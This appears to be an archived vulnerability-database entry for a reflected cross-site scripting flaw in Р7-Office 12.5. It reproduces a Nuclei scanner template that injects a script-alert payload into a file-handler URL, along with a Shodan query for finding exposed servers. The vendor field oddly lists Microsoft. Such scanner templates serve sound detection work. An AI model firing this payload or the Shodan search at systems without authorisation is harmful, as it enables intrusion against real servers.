---
title: 'p7-office-xss: Р7-Office 12.5 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: microsoft
product: Р7-Office
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/p7-office-xss.yaml
biupoc_url: https://poc.biu.life/ti/0HrmGnvlsMoq2gG2bzocEZ0M6aCUJtmZaiXhHb2cJA5nJ4lcnS7f5tmkG0L7sPwRtJN1aa3l-SDXziI4jIji5jEkyq8RPCRzyC4
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/p7-office-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/p7-office-xss.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.0
- https://cve.imfht.com/poc_detail/394f0be2c6166b28efab822d0a8c81ddafcfde04
- https://tadviser.com/index.php/Product:P7_Office
---

# p7-office-xss: Р7-Office 12.5 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0HrmGnvlsMoq2gG2bzocEZ0M6aCUJtmZaiXhHb2cJA5nJ4lcnS7f5tmkG0L7sPwRtJN1aa3l-SDXziI4jIji5jEkyq8RPCRzyC4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Р7-Office
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A failure to implement proper measures to protect the structure of the web page in the P7-Office corporate server could have allowed a remote attacker to perform a cross-site scripting (XSS) attack.

## PoC

```yaml
id: p7-office-xss

info:
  name: Р7-Office 12.5 - Cross-Site Scripting
  author: 0xpugal
  severity: medium
  description: |
    A failure to implement proper measures to protect the structure of the web page in the P7-Office corporate server could have allowed a remote attacker to perform a cross-site scripting (XSS) attack.
  remediation: |
    Upgrade to the latest version to mitigate this vulnerability.
  reference:
    - https://bdu.fstec.ru/vul/2024-04635
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Р7-Офис"
  tags: p7office,xss,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/Products/Files/HttpHandlers/filehandler.ashx?action=thumb&fileid=%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'Can not convert id:'
          - '<script>alert(document.domain)</script>'
        condition: and

      - type: word
        part: content_type
        words:
          - 'text/html'

      - type: status
        status:
          - 500
# digest: 4a0a00473045022100de042a128de17dff1302c2bc41f99b87f939194d3548b0b39fbc6db66da6bf27022002e8a9b423936873a4cf9f5905325ad5360634681e255eb8b64f89682df9cc29:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_p7-office-xss-7-office-12-5-cross-site-scripting.yaml`](../../pocs/2025/2025_p7-office-xss-7-office-12-5-cross-site-scripting.yaml)


## 参考链接

- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/p7-office-xss.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/p7-office-xss.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.3.0
- https://cve.imfht.com/poc_detail/394f0be2c6166b28efab822d0a8c81ddafcfde04
- https://tadviser.com/index.php/Product:P7_Office
